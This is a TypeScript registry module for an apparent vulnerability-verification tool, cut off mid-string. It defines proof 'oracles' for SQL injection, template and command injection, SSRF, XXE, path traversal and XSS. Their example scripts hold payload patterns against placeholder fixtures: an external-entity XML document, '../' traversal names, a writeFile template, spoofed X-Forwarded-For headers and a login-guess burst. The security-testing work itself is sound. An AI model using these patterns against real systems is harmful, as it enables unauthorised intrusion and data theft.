/**
 * `ORACLE_SPEC_REGISTRY` (`layer: verify`): the ONE manifest of every proof-script oracle the prove host settles.
 * Each route spec carries its routing metadata plus one contract per script mode (roles, role synonyms the
 * settlement reads, host mints, `kovo.args` params, arm chronology, a neutral `Fixture-A..D` example). The dialect
 * catalog and `ORACLE_ROUTES` are derived from it; registered kernel v8 families are listed beside the routes.
 * `SDK_MINT_SPECS` is the one `kovo.mint(kind)` table and `parseProveJsonPath` the one JSON path grammar.
 *
 * Mode rows use one compact, load-validated `spec` = `'<dialectId> <mode> | <premise> | <roles>'`: premise =
 * space-separated mint kinds plus `+anon` (an anonymous denied control) / `+witness` (a host-attested witness);
 * roles = required roles in chronology groups separated by `>` (unordered inside a group), then `?` + optional roles.
 */
import type { BooleanPairStyle } from '../../kernel/support/boolean-pair.ts'
import { REGISTERED_V8_FAMILIES } from '../../oracle-spec.ts'
import { personaPreamble, type PersonaPairing } from './oracle-spec-persona-preamble.ts'
import { AUTHZ_ROUTE_ROWS } from './oracle-spec-authz-rows.ts'
import {
  CREDENTIAL_REDEMPTION_ROW,
  FORCED_SESSION_INVALIDATION_ROW,
} from './oracle-spec-session-lifecycle-rows.ts'
import { BROWSER_CSRF_ROW } from './oracle-spec-cross-site-rows.ts'
import { STORED_COMPUTE_EXPR_MODE } from './oracle-spec-recipe-copy.ts'
import { MINT_CONTRACT } from './prove-mint-contract.ts'
import {
  V8_MODE_ROWS,
  V8_PERSONAS,
  type V8KernelSubRule,
  type V8ModeRow,
} from './oracle-spec-v8-rows.ts'

export interface SdkMintSpec {
  /** `handle`: a string sent verbatim; `record`: a frozen object. */
  readonly returns: 'handle' | 'record'
  /** True when a catalog dialect may name this kind as its host-minted premise. */
  readonly dialectPremise: boolean
  /** Every accepted option key of `kovo.mint(kind, opts)`. */
  readonly optionKeys: readonly string[]
  /** Accepted `{ format }` values (empty: the kind takes no `format`). */
  readonly formats: readonly string[]
  readonly summary: string
}
const sdkMint = <P extends boolean>(
  returns: SdkMintSpec['returns'],
  dialectPremise: P,
  optionKeys: readonly string[],
  summary: string,
  formats: readonly string[] = [],
) => Object.freeze({ returns, dialectPremise, optionKeys, formats, summary })
const FMT = MINT_CONTRACT.canaryFormats
const OOB_CARRIERS = MINT_CONTRACT.oobCarriers.map(c => `'${c}'`).join(' | ')
const OPERAND_FMT = ['numeric', 'alphanumeric']
/** Every `kovo.mint(kind)` the prove host implements. */
export const SDK_MINT_SPECS = Object.freeze({
  victimCanary: sdkMint('handle', true, ['format'], 'Victim canary (cross-tenant reach).', FMT),
  mutationCanary: sdkMint('handle', true, ['format'], 'Attacker value a readback must carry.', FMT),
  mathChallenge: sdkMint(
    'record',
    true,
    ['openDelim', 'closeDelim', 'template', 'mode'],
    '{ expr, benign }',
  ),
  booleanPair: sdkMint(
    'record',
    true,
    ['baseValue', 'style', 'param', 'sqlBreakout'],
    '{ base, true/falseArm }',
  ),
  booleanOperands: sdkMint('record', false, ['format'], '{ a, bEqual, bUnequal }', OPERAND_FMT),
  oobCanary: sdkMint('handle', true, ['carrier'], `OOB URL; carrier: ${OOB_CARRIERS}.`),
  fsSentinel: sdkMint('record', true, ['webRoot'], '{ path, dir, nonce } outside the served root.'),
  fsSnapshot: sdkMint('record', true, [], '{ seq, entries } of the fsSentinel drop dir.'),
  blindExecChallenge: sdkMint(
    'record',
    true,
    ['template', 'control'],
    '{ control, exprA, exprB }: two 31-bit {a}*{b} pairs.',
  ),
  corsCanaryOrigin: sdkMint('handle', true, [], 'Unregistered canary `Origin`.'),
  redirectCanary: sdkMint('handle', true, [], 'Canary URL an open redirect must reach.'),
  archiveEntryCanary: sdkMint('handle', true, [], 'Hex canary an archive entry name carries.'),
  timingDose: sdkMint(
    'handle',
    true,
    ['unitSeconds', 'mechanism'],
    'Dose-0 delay literal (0/u/2u replay).',
  ),
  passwordCanary: sdkMint(
    'record',
    false,
    ['persona'],
    "{ kind, value }: >=128-bit password, armed only on this round's own sign-in.",
  ),
  membershipDecoy: sdkMint(
    'handle',
    false,
    ['permutes'],
    'Host permutation decoy of an owner canary (field_scope_rls membership).',
  ),
  browserExecNonce: sdkMint(
    'handle',
    false,
    [],
    'browser_exec sink nonce: plant it, arm kovo.browser with it.',
  ),
} satisfies Readonly<Record<string, SdkMintSpec>>)

export type SdkMintKind = keyof typeof SDK_MINT_SPECS
/** Mint kinds a catalog dialect may name as its premise (`dialectPremise: true`). */
export type ProveMintKind = {
  [K in SdkMintKind]: (typeof SDK_MINT_SPECS)[K]['dialectPremise'] extends true ? K : never
}[SdkMintKind]

/**
 * Record mints that discharge a dialect premise in its place: `booleanOperands` composes the same host-minted
 * true/false comparison arms as `booleanPair` (byte-parity checked by the host), so either satisfies it.
 */
const PREMISE_MINT_SUBSTITUTES: Readonly<Partial<Record<ProveMintKind, readonly SdkMintKind[]>>> =
  Object.freeze({ booleanPair: Object.freeze(['booleanOperands'] as const) })

/** Every mint kind that satisfies the premise `kind` (the premise itself first). */
export function premiseMintAlternatives(kind: ProveMintKind): readonly SdkMintKind[] {
  return [kind, ...(PREMISE_MINT_SUBSTITUTES[kind] ?? [])]
}

/** RFC 6901 pointer (`/a/0/b`), dotted path (`a.0.b`) or segment array; malformed input throws `TypeError`. */
const unescapePointer = (x: string): string => x.replace(/~1/g, '/').replace(/~0/g, '~')

export function parseProveJsonPath(raw: string | readonly string[]): readonly string[] {
  const fail = (why: string): never => {
    throw new TypeError(`json path: ${why}`)
  }
  let segs: readonly unknown[]
  if (Array.isArray(raw)) segs = raw
  else if (typeof raw !== 'string' || raw.length === 0)
    segs = fail('expected a non-empty pointer, dotted path or array')
  else if (!raw.startsWith('/')) segs = raw.split('.')
  else if (/~(?![01])/.test(raw)) segs = fail(`invalid "~" escape in "${raw}"`)
  else segs = raw.slice(1).split('/').map(unescapePointer)
  if (segs.length === 0) fail('empty segment array')
  const bad = segs.findIndex(x => typeof x !== 'string' || x.length === 0 || /\s/.test(x))
  if (bad >= 0) fail(`segment [${bad}] must be a non-empty, whitespace-free string`)
  return Object.freeze(segs as string[])
}

const SETTLEMENT_KINDS = [
  'tenancy',
  'intra_tenant_rbac',
  'query_differential',
  'compute_expr',
  'file_boundary',
  'auth_state_machine',
  'header_contract',
  'missing_authentication',
  'signed_url_upload_policy',
  'egress_exfil',
  'protocol_state',
  'timing_dose',
  'blind_exec_sentinel',
  'browser_exec',
  'field_scope_rls',
  'terminal',
] as const
/** Host settlement a route is evaluated by (all settle through the untouched confirmation kernel). */
export type ProveSettlementKind = (typeof SETTLEMENT_KINDS)[number]

export interface OracleParamSpec {
  readonly name: string
  /** `json_path` values are read with `parseProveJsonPath`; `json` = one structured JSON value. */
  readonly type: 'string' | 'json_path' | 'json'
  readonly summary: string
}

/** Script syntax the dialect fixes (template delimiters or a boolean quoting style). */
export type OracleModeSyntax =
  | { readonly kind: 'none' }
  | { readonly kind: 'delimiters'; readonly openDelim: string; readonly closeDelim: string }
  | { readonly kind: 'boolean_style'; readonly booleanStyle: BooleanPairStyle }

export interface OracleModeSpec {
  readonly dialectId: string
  readonly mode: string
  /** Resolved persona pairing (arity: `MINT_CONTRACT.personaArity`); the example's preamble binds it. */
  readonly personas: PersonaPairing
  readonly requiredRoles: readonly string[]
  readonly optionalRoles: readonly string[]
  /** Canonical role -> synonyms the settlement also reads (canonical first). */
  readonly roleAliases: Readonly<Record<string, readonly string[]>>
  readonly requiredMints: readonly ProveMintKind[]
  readonly requiredParams: readonly OracleParamSpec[]
  /** Arm order: every role of group i is recorded before any role of group i + 1. */
  readonly chronologyGroups: readonly (readonly string[])[]
  readonly requiresAnonControl: boolean
  /** `+witness`: a host-attested premise the settlement checks (source handler witness, settlement-minted nonce). */
  readonly requiresHostWitness: boolean
  readonly syntax: OracleModeSyntax
  readonly exampleScript: string
}

export interface RouteOracleSpec {
  readonly kind: 'route'
  readonly canonicalName: string
  readonly aliases: readonly string[]
  readonly summary: string
  readonly settlement: ProveSettlementKind
  /** Route persona pairing: `cross_tenant` needs two attested tenants (Run facts flags it on single-tenant runs). */
  readonly personas: PersonaPairing
  /** Script-mode default when the caller omits `mode`. */
  readonly defaultMode?: string
  /** Kernel single-hop vulnClass used when the oracle name itself has no kernel spec. */
  readonly kernelVulnClass: string
  /** Choreography sentence rendered beside the route in oracle catalogs. */
  readonly note?: string
  readonly modes: readonly OracleModeSpec[]
}

/** One kernel v8 sub-rule contract: its roles are the kernel role fields the script's `role` tags bind. */
export interface V8FamilyModeSpec extends OracleModeSpec {
  /** Role fields the family's control-legitimacy stage reads as its denied control(s). */
  readonly controlRoles: readonly string[]
  /** Role field the family's control-legitimacy stage reads as the probe. */
  readonly probeRole: string
  /** `mode_forwarded`: `mode` is the kernel's exact `mode` (settlement forwards it); `role_inferred`: never sent. */
  readonly kernelSubRule: V8KernelSubRule
}

export interface V8FamilyOracleSpec {
  readonly kind: 'v8_family'
  readonly canonicalName: string
  readonly summary: string
  /** One contract per kernel sub-rule (the kernel infers it from the bound role fields); `[]` = none registered. */
  readonly modes: readonly V8FamilyModeSpec[]
}

export type OracleSpec = RouteOracleSpec | V8FamilyOracleSpec

/** One compact mode row (see the module doc for the `spec` notation). */
interface ModeRow {
  /** `'<dialectId> <mode> | <premise> | <roles>'`. */
  readonly spec: string
  /** Script body; the persona preamble is prepended. */
  readonly ex: string
  readonly aliases?: Readonly<Record<string, readonly string[]>>
  readonly params?: readonly OracleParamSpec[]
  readonly syntax?: OracleModeSyntax
  /** This mode's persona pairing when it differs from its route's (the route's `personas` is the default). */
  readonly personas?: PersonaPairing
}
/** `route` = `[canonical, settlement, kernelVulnClass]`. */
interface RouteRow {
  readonly route: readonly [canonical: string, settlement: string, kernelVulnClass: string]
  readonly personas: PersonaPairing
  readonly aliases?: readonly string[]
  readonly summary: string
  readonly defaultMode?: string
  readonly note?: string
  readonly modes: readonly ModeRow[]
}

const words = (s: string): string[] => s.split(/\s+/).filter(Boolean)
const p = (name: string, type: OracleParamSpec['type'], summary: string): OracleParamSpec =>
  Object.freeze({ name, type, summary })
const isPremiseMint = (k: string): k is ProveMintKind =>
  Object.hasOwn(SDK_MINT_SPECS, k) && SDK_MINT_SPECS[k as SdkMintKind].dialectPremise

function compileMode(r: ModeRow, personas: PersonaPairing): OracleModeSpec {
  const fail = (why: string): never => {
    throw new TypeError(`oracle-spec-registry: mode row "${r.spec}": ${why}`)
  }
  const segments = r.spec.split('|')
  const [head = '', premiseText = '', roles = ''] = segments
  const [dialectId = '', mode = '', more] = words(head)
  if (!mode || more !== undefined || segments.length !== 3)
    fail('expected "<dialectId> <mode> | <premise> | <roles>"')
  const premise = words(premiseText)
  const flags = premise.filter(t => t.startsWith('+'))
  const mints = premise.filter(t => !t.startsWith('+'))
  for (const f of flags) if (f !== '+anon' && f !== '+witness') fail(`unknown premise flag ${f}`)
  for (const k of mints) if (!isPremiseMint(k)) fail(`unknown premise mint ${k}`)
  if (r.ex.trim() === '') fail('empty example script')
  if (!Object.hasOwn(MINT_CONTRACT.personaArity, personas))
    fail(`missing personaArity entry for pair ${personas}`)
  const [required = '', optional = ''] = roles.split('?')
  // An empty required-roles column: the row's host primitive records its own evidence (no script role tag exists).
  const groups = required.trim() === '' ? [] : required.split('>').map(words)
  if (groups.some(g => g.length === 0)) fail('empty role group')
  return Object.freeze({
    dialectId,
    mode,
    personas,
    requiredRoles: Object.freeze(groups.flat()),
    optionalRoles: Object.freeze(words(optional)),
    roleAliases: Object.freeze(r.aliases ?? {}),
    requiredMints: Object.freeze(mints.filter(isPremiseMint)),
    requiredParams: Object.freeze(r.params ?? []),
    chronologyGroups: Object.freeze(groups.map(g => Object.freeze(g))),
    requiresAnonControl: flags.includes('+anon'),
    requiresHostWitness: flags.includes('+witness'),
    syntax: Object.freeze(r.syntax ?? { kind: 'none' }),
    exampleScript: personaPreamble(personas) + r.ex.trim(),
  })
}

const FILE_ALIASES = { benignControl: ['control'], variant: ['probe'] }
const HEADER_ALIASES = { variant: ['probe'], control: ['benignControl'] }
const BOOLEAN_EX = `const m = kovo.mint('booleanPair', { baseValue: '42' })
for (const role of ['base', 'trueArm', 'falseArm'])
  await kovo.http(a.id, '/fixture-b/search', { query: { id: m[role] }, role: role === 'base' ? 'baseline' : role })`
const fileWriteEx = `const s = kovo.mint('fsSentinel', { webRoot: '/srv/fixture-c' })
kovo.mint('fsSnapshot')
await kovo.http(a.id, 'POST /fixture-c/upload', { json: { name: 'ok.txt', data: 'x' }, role: 'benignControl' })
kovo.mint('fsSnapshot')
await kovo.http(a.id, 'POST /fixture-c/upload', { json: { name: '../..' + s.dir + '/k', data: s.nonce }, role: 'variant' })
kovo.mint('fsSnapshot')`
const MIXED_OP_RACE_MODE: ModeRow = {
  spec: 'protocol_state_mixed_op_race mixed_op_race | mutationCanary | freshState parallel serial afterRead',
  params: [
    p('invariant', 'string', 'count_exceeds_serial or mutually_exclusive_ops.'),
    p(
      'allowedLimit',
      'json',
      'count_exceeds_serial: max effects the invariant permits per fresh state.',
    ),
  ],
  ex: `kovo.bind({ params: { invariant: 'mutually_exclusive_ops' } })
const fresh = () => kovo.http(a.id, 'POST /fixture-a/wallet/reset', { json: { nonce: kovo.mint('mutationCanary') }, role: 'freshState' })
const op = (path, role) => kovo.http(a.id, 'POST /fixture-a/wallet/' + path, { json: { memo: kovo.mint('mutationCanary') }, role })
for (const pair of [['payout', 'transfer'], ['transfer', 'payout']]) {
  await fresh()
  for (const path of pair) await op(path, 'serial')
  await kovo.http(a.id, '/fixture-a/wallet/ledger', { role: 'afterRead' })
}
await fresh()
await kovo.sync([() => op('payout', 'parallel'), () => op('transfer', 'parallel')])
await kovo.http(a.id, '/fixture-a/wallet/ledger', { role: 'afterRead' })`,
}
const ROUTE_ROWS: readonly RouteRow[] = [
  AUTHZ_ROUTE_ROWS.cross_tenant_read,
  AUTHZ_ROUTE_ROWS.cross_tenant_write,
  AUTHZ_ROUTE_ROWS.tenancy_handle_squat,
  {
    personas: 'cross_tenant',
    route: ['tenancy_aggregate_count', 'tenancy', 'bola'],
    summary:
      "Reads of one scalar count by 3 tenants' personas each move +1 per victim-tenant create, -1 per delete, 0 without.",
    defaultMode: 'step_linearity',
    modes: [
      {
        spec: 'tenancy_aggregate_count step_linearity | victimCanary +anon | countRead > plant > unplant',
        ex: `const c = kovo.personas.find(p => p.authenticated && p.tenant !== null && p.tenant !== a.tenant && p.tenant !== b.tenant)
if (!c) throw new Error('needs a third-tenant control reader')
const rd = async () => { for (const p of [a, c, b]) await kovo.http(p.id, '/fixture-a/stats', { role: 'countRead' }) }
await rd(); await rd()
let id
for (const _ of [0, 1]) {
  id = (await kovo.http(b.id, 'POST /fixture-a/items', { json: { name: kovo.mint('victimCanary') }, role: 'plant' })).json().id
  await rd()
}
await kovo.http(b.id, 'DELETE /fixture-a/items/' + id, { role: 'unplant' })
await rd()`,
      },
    ],
  },
  AUTHZ_ROUTE_ROWS.intra_tenant_rbac,
  AUTHZ_ROUTE_ROWS.field_scope_rls,
  {
    personas: 'same_tenant',
    route: ['sensitive_disclosure', 'field_scope_rls', 'info_disclosure'],
    summary:
      "b reads a value an outranking same-tenant peer is denied, or b's own same request omits.",
    defaultMode: 'secret_mint',
    modes: [
      {
        spec: 'sensitive_disclosure_secret_mint secret_mint | mutationCanary +anon | lowBefore > plant > exposure ? peerControl served withheld',
        params: [p('fieldPath', 'json_path', 'Secret path.')],
        ex: `kovo.bind({ params: { fieldPath: '/memo' } })
const n = '/fixture-a/notes/n-1', c = n + '/card'
await kovo.http(b.id, c, { role: 'lowBefore' })
await kovo.http(a.id, n, { method: 'PATCH', json: { memo: kovo.mint('mutationCanary') }, role: 'plant' })
await kovo.http(b.id, c, { role: 'exposure' })`,
      },
      {
        spec: 'sensitive_disclosure_projection projection_differential | +anon | privileged lowBefore > exposure ? peerControl',
        params: [
          p('privilegedEntityPath', 'json_path', 'Privileged id.'),
          p('privilegedFieldPath', 'json_path', 'Withheld field.'),
          p('exposureEntityPath', 'json_path', 'Exposure id.'),
          p('exposureFieldPath', 'json_path', 'Leaked field.'),
        ],
        ex: `kovo.bind({ params: { privilegedEntityPath: '/id', privilegedFieldPath: '/pay', exposureEntityPath: '/id', exposureFieldPath: '/pay' } })
const ns = ['n-1', 'n-2'].map(id => '/fixture-a/notes/' + id)
for (const n of ns) for (const [p, role] of [[a, 'privileged'], [b, 'lowBefore']]) await kovo.http(p.id, n, { role })
for (const n of ns) await kovo.http(b.id, n + '/card', { role: 'exposure' })`,
      },
    ],
  },
  {
    personas: 'any',
    route: ['query_differential', 'query_differential', 'sqli'],
    aliases: ['boolean', 'sqli_boolean', 'sqli_error', 'nosqli'],
    summary: 'Host-minted boolean arms flip the response; the benign baseline stays stable.',
    modes: [
      ...(['numeric', 'single_quote', 'double_quote'] as const).map(style => ({
        spec: `query_differential_${style} sqli_boolean | booleanPair | baseline trueArm falseArm`,
        ex: BOOLEAN_EX.replace("'42' }", `'42', style: '${style}' }`),
        syntax: { kind: 'boolean_style', booleanStyle: style } as const,
      })),
      ...(
        [
          ['query_differential_error', 'sqli_error'],
          ['query_differential_nosqli', 'nosqli'],
        ] as const
      ).map(([id, mode]) => ({
        spec: `${id} ${mode} | booleanPair | baseline trueArm falseArm`,
        ex: BOOLEAN_EX,
      })),
    ],
  },
  {
    personas: 'any',
    route: ['compute_expr', 'compute_expr', 'ssti'],
    aliases: ['template_eval', 'ssti', 'cmdi', 'code_eval'],
    summary: 'A host-minted arithmetic expression runs server-side; its twin does not.',
    note:
      "No infix '*' in target syntax: kovo.mint('mathChallenge', { template }) takes the whole expression: " +
      'one {a}, one {b} slot.',
    modes: (
      [
        ['compute_expr_template', 'ssti', '{{', '}}'],
        ['compute_expr_eval', 'code_eval', '${', '}'],
        ['compute_expr_cmdi', 'cmdi', '{{', '}}'],
      ] as const
    )
      .map(([id, mode, openDelim, closeDelim]): ModeRow => ({
        spec: `${id} ${mode} | mathChallenge | benignControl > probe`,
        ex: `const m = kovo.mint('mathChallenge', { openDelim: '${openDelim}', closeDelim: '${closeDelim}' })
await kovo.http(a.id, '/fixture-b/render', { query: { q: m.benign }, role: 'benignControl' })
await kovo.http(a.id, '/fixture-b/render', { query: { q: m.expr }, role: 'probe' })`,
        syntax: { kind: 'delimiters', openDelim, closeDelim } as const,
      }))
      .concat(STORED_COMPUTE_EXPR_MODE),
  },
  {
    personas: 'any',
    route: ['oob_custody', 'terminal', 'oob'],
    aliases: ['oob', 'ssrf', 'blind_ssrf', 'xxe', 'blind_oob'],
    summary: 'The target calls back the host-minted out-of-band canary.',
    note:
      "Required: a bare kovo.mint('oobCanary', { carrier: 'inert' }) in its OWN role:'control' exchange " +
      "on the probe's route + slot. Create -> trigger flows: the SAME create -> id -> trigger (role:'afterRead') " +
      "per arm, control first; never resend a canary. Blind: carrier: 'imds' | " +
      "'internal'. blind_oob = any other server-side lookup (command, template, naming). A bare " +
      'webhook fetch is by design: bind a readback or internal carrier, or prove egress_exfil.',
    modes: [
      {
        spec: 'oob_custody ssrf | oobCanary | probe ? afterRead',
        ex: `for (const [url, role] of [[kovo.mint('oobCanary', { carrier: 'inert' }), 'control'], [kovo.mint('oobCanary'), 'probe']]) {
  const r = await kovo.http(a.id, 'POST /fixture-b/webhooks', { json: { url }, role })
  await kovo.http(a.id, 'POST /fixture-b/webhooks/' + r.json().id + '/deliver', { role: 'afterRead' })
}`,
      },
      {
        spec: 'oob_custody_xxe xxe | oobCanary | probe ? afterRead',
        ex: `const doc = url => '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY e SYSTEM "' + url + '">]><r>&e;</r>'
for (const [url, role] of [[kovo.mint('oobCanary', { carrier: 'inert' }), 'control'], [kovo.mint('oobCanary'), 'probe']])
  await kovo.http(a.id, 'POST /fixture-b/import', { headers: { 'Content-Type': 'application/xml' }, body: doc(url), role })`,
      },
      {
        spec: 'oob_custody_blind_oob blind_oob | oobCanary | probe ? afterRead',
        ex: `for (const [target, role] of [[kovo.mint('oobCanary', { carrier: 'inert' }), 'control'], [kovo.mint('oobCanary'), 'probe']])
  await kovo.http(a.id, 'POST /fixture-b/diagnostics', { json: { target }, role })`,
      },
    ],
  },
  {
    personas: 'any',
    route: ['file_boundary', 'file_boundary', 'path_traversal'],
    aliases: ['path_traversal'],
    summary: 'A request reads or writes the host-planted sentinel outside the served root.',
    defaultMode: 'out_of_root_read',
    note:
      "kovo.mint('fsSentinel', { webRoot }) plants the secret file; the read-mode " +
      "role:'variant' body must carry it, write modes " +
      "need kovo.mint('fsSnapshot') before / after role:'benignControl' and after role:'variant'; " +
      "archive_entry_traversal: a's role:'upload' stores a name carrying kovo.mint('archiveEntryCanary'), b's ZIP " +
      "role:'variant' has a ../ entry carrying it, b's same-route role:'benignControl' ZIP none.",
    modes: [
      {
        spec: 'file_boundary out_of_root_read | fsSentinel | baseline benignControl variant',
        aliases: FILE_ALIASES,
        ex: `const s = kovo.mint('fsSentinel', { webRoot: '/srv/fixture-c' })
for (const [name, role] of [['readme.txt', 'baseline'], ['notes.txt', 'benignControl'], ['../../..' + s.path, 'variant']])
  await kovo.http(a.id, '/fixture-c/files', { query: { name }, role })`,
      },
      ...(
        [
          ['file_boundary_write', 'out_of_root_write'],
          ['file_boundary_archive_slip', 'archive_slip'],
        ] as const
      ).map(([id, mode]) => ({
        spec: `${id} ${mode} | fsSentinel fsSnapshot | benignControl > variant`,
        aliases: FILE_ALIASES,
        ex: fileWriteEx,
      })),
      {
        spec: 'file_boundary_archive_entry archive_entry_traversal | archiveEntryCanary | upload benignControl > variant',
        aliases: FILE_ALIASES,
        personas: 'distinct_principals',
        ex: `const k = kovo.mint('archiveEntryCanary')
await kovo.http(a.id, 'POST /fixture-c/files', { json: { name: '../../' + k + '.txt', share: b.id }, role: 'upload' })
for (const [from, role] of [[b.id, 'benignControl'], [a.id, 'variant']])
  await kovo.http(b.id, '/fixture-c/files.zip', { query: { from }, role })`,
      },
    ],
  },
  AUTHZ_ROUTE_ROWS.auth_state_machine,
  {
    personas: 'any',
    route: ['header_contract', 'header_contract', 'open_redirect'],
    aliases: ['cors_credentialed_read', 'cors', 'open_redirect'],
    summary: 'A credentialed CORS read honors the canary origin, or a redirect hits the canary.',
    note:
      "One surface. CORS: credentialed read with kovo.mint('corsCanaryOrigin') as Origin vs an anonymous " +
      "control; open_redirect: a 3xx to kovo.mint('redirectCanary') (query or body param only) vs a later control.",
    modes: [
      {
        spec: 'header_contract_cors cors_credentialed_read | corsCanaryOrigin +anon | control variant',
        aliases: HEADER_ALIASES,
        ex: `await kovo.http('anonymous', '/fixture-b/me', { role: 'control' })
await kovo.http(a.id, '/fixture-b/me', { headers: { Origin: kovo.mint('corsCanaryOrigin') }, role: 'variant' })`,
      },
      {
        spec: 'header_contract_open_redirect open_redirect | redirectCanary | control variant',
        aliases: HEADER_ALIASES,
        ex: `await kovo.http(a.id, '/fixture-b/go', { query: { next: kovo.mint('redirectCanary') }, role: 'variant' })
await kovo.http(a.id, '/fixture-b/go', { query: { next: '/home' }, role: 'control' })`,
      },
    ],
  },
  AUTHZ_ROUTE_ROWS.missing_authentication,
  {
    personas: 'any',
    route: ['anti_abuse_parity', 'missing_authentication', 'auth_bypass'],
    summary: 'Distinct invalid guesses meet no lockout or throttle; a valid login then succeeds.',
    modes: [
      {
        spec: 'anti_abuse_credential_burst credential_burst | +witness | invalidGuess > validControl ? tokenReadback',
        ex: `const login = (password, role) => kovo.http('anonymous', 'POST /fixture-a/login', { json: { email: 'a@fixture-a.test', password }, role })
for (let i = 0; i < 15; i++) await login('wrong-' + i, 'invalidGuess')
await login('fixture-a-seed-pass', 'validControl')`,
      },
    ],
  },
  {
    personas: 'any',
    route: ['signed_url_upload_policy', 'signed_url_upload_policy', 'signed_url_mint'],
    summary: "A minted upload URL omits its source handler's size bounds.",
    note:
      "role:'probe' = the 2xx JSON upload-URL mint; kovo.args.handler = its host AST-attested mint handler, " +
      'kovo.args.mintedUrl = the URL the kernel re-checks for size bounds.',
    modes: [
      {
        spec: 'signed_url_upload_mint upload_url_mint | +witness | probe',
        params: [p('handler', 'json', 'Mint handler ref { handlerFile, handlerSymbol }.')],
        ex: `const r = await kovo.http(a.id, 'POST /fixture-a/uploads/sign', { json: { name: 'a.png' }, role: 'probe' })
console.log('minted', r.status)`,
      },
    ],
  },
  {
    personas: 'cross_tenant',
    route: ['egress_exfil', 'egress_exfil', 'cross_tenant_exfiltration'],
    summary:
      "a's request makes the target send b's seeded secret to a's out-of-band canary; a silent twin does not.",
    modes: [
      {
        spec: 'egress_exfil_webhook egress_exfil | victimCanary oobCanary | victimSetup > control > probe',
        ex: `const s = await kovo.http(b.id, 'POST /fixture-a/notes', { json: { body: kovo.mint('victimCanary') }, role: 'victimSetup' })
const own = await kovo.http(a.id, 'POST /fixture-a/notes', { json: { body: 'own note' } })
for (const [r, role] of [[own, 'control'], [s, 'probe']])
  await kovo.http(a.id, 'POST /fixture-a/export', { json: { noteId: r.json().id, webhook: kovo.mint('oobCanary') }, role })`,
      },
    ],
  },
  {
    // C56 M8 `mixed_op_race` joins the `protocol_state` sub-oracles here (its host shaping is in
    // `prove-protocol-race-settlement.ts`); the other sub-oracle rows live in `oracle-spec-authz-rows.ts`.
    ...AUTHZ_ROUTE_ROWS.protocol_state,
    aliases: [...(AUTHZ_ROUTE_ROWS.protocol_state.aliases ?? []), 'mixed_op_race'],
    note:
      `${AUTHZ_ROUTE_ROWS.protocol_state.note ?? ''} mixed_op_race = ONE kovo.sync run of role:'parallel' ` +
      "arms + role:'serial' controls (sent first), each on its own freshState (count_exceeds_serial: 1 same-op serial run; " +
      'mutually_exclusive_ops: A->B then B->A).',
    modes: [...AUTHZ_ROUTE_ROWS.protocol_state.modes, MIXED_OP_RACE_MODE],
  },
  FORCED_SESSION_INVALIDATION_ROW,
  CREDENTIAL_REDEMPTION_ROW,
  {
    personas: 'any',
    route: ['timing_dose', 'timing_dose', 'sqli_time'],
    summary: 'Latency tracks a host-scheduled 0 / u / 2u delay dose.',
    note:
      "mode = delay mechanism; send the kovo.mint('timingDose', { unitSeconds }) handle in ONE request (dose 0); " +
      'the host replays it on a random interleaved 0 / u / 2u schedule. Zero-dose baseline required.',
    modes: (
      [
        ['timing_dose_mysql_sleep', 'mysql_sleep'],
        ['timing_dose_pg_sleep', 'pg_sleep'],
        ['timing_dose_mssql_waitfor', 'mssql_waitfor_delay'],
        ['timing_dose_oracle_dbms_lock', 'oracle_dbms_sleep'],
        ['timing_dose_shell_sleep', 'shell_sleep'],
      ] as const
    ).map(([id, mode]) => ({
      spec: `${id} ${mode} | timingDose | probe`,
      ex: `const d = kovo.mint('timingDose', { unitSeconds: 1, mechanism: '${mode}' })
await kovo.http(a.id, '/fixture-b/report', { query: { id: '1' }, role: 'baseline' })
await kovo.http(a.id, '/fixture-b/report', { query: { id: '1 ' + d }, role: 'probe' }) // d inside the ${mode} delay call`,
    })),
  },
  {
    personas: 'any',
    route: ['blind_exec_sentinel', 'blind_exec_sentinel', 'rce'],
    aliases: ['blind_exec'],
    summary:
      'Two host-minted operand products land as new files in the sentinel dir; the control does not.',
    note:
      "kovo.mint('blindExecChallenge', { template }) renders your {a} / {b} code template per host pair; send " +
      ".control, .exprA, .exprB once each (same field and request), kovo.mint('fsSnapshot') before the " +
      'control and after every send.',
    modes: [
      {
        spec: 'blind_exec_sentinel blind_exec | fsSentinel fsSnapshot blindExecChallenge | control > probe',
        ex: `const s = kovo.mint('fsSentinel', { webRoot: '/srv/fixture-c' })
const c = kovo.mint('blindExecChallenge', { template: "{{ writeFile('" + s.dir + "/k', {a}*{b}) }}" })
kovo.mint('fsSnapshot')
await kovo.http(a.id, 'POST /fixture-c/preview', { json: { expr: c.control }, role: 'control' })
kovo.mint('fsSnapshot')
for (const e of [c.exprA, c.exprB]) {
  await kovo.http(a.id, 'POST /fixture-c/preview', { json: { expr: e }, role: 'probe' })
  kovo.mint('fsSnapshot')
}`,
      },
    ],
  },
  AUTHZ_ROUTE_ROWS.auth_bypass,
  {
    personas: 'any',
    route: ['xff_ratelimit_bypass', 'missing_authentication', 'auth_bypass'],
    summary: 'A rotated client-IP header resets the rate limit.',
    modes: [
      {
        spec: 'xff_ratelimit_bypass xff_bypass | +witness | baseline > spoofed > spoofedFollowUp postSpoofControl',
        ex: `const hit = (ip, role) => kovo.http(a.id, '/fixture-a/search', { headers: { 'X-Forwarded-For': ip }, role })
for (const r of ['baseline', 'baseline', 'baseline']) await hit('203.0.113.7', r)
for (const r of ['spoofed', 'spoofedFollowUp']) await hit('198.51.100.9', r)
await hit('203.0.113.7', 'postSpoofControl')`,
      },
    ],
  },
  {
    personas: 'any',
    route: ['app_stated_limits', 'missing_authentication', 'auth_bypass'],
    summary: 'A header lifts a held limit.',
    modes: [
      {
        spec: 'limits header | mutationCanary | baseline > varied > recheck ? entitled',
        aliases: {
          baseline: ['baselineDenied'],
          varied: ['variedAllowed'],
          recheck: ['recheckDenied'],
        },
        ex: `for (const role of ['baseline', 'varied', 'recheck'])
  await kovo.http(a.id, '/fixture-a/r', { headers: role === 'varied' ? { 'X-Hop': kovo.mint('mutationCanary') } : {}, role })`,
      },
    ],
  },
  BROWSER_CSRF_ROW,
  {
    personas: 'distinct_principals',
    route: ['xss_stored', 'browser_exec', 'browser_exec'],
    aliases: ['xss_reflected', 'xss_dom'],
    summary:
      'A planted host-minted sink nonce executes in an attested browser navigation; its clean twin does not.',
    note:
      'The oracle name (or kovo.bind({ params: { vulnClass } })) is the xss class. ' +
      'Only markup that EXECUTES __kovoAttestExecution(<handle>) when it renders attests; reflected text never ' +
      "does. Visit several views; fit the sanitizer's parse context; a 500 = a length ceiling. " +
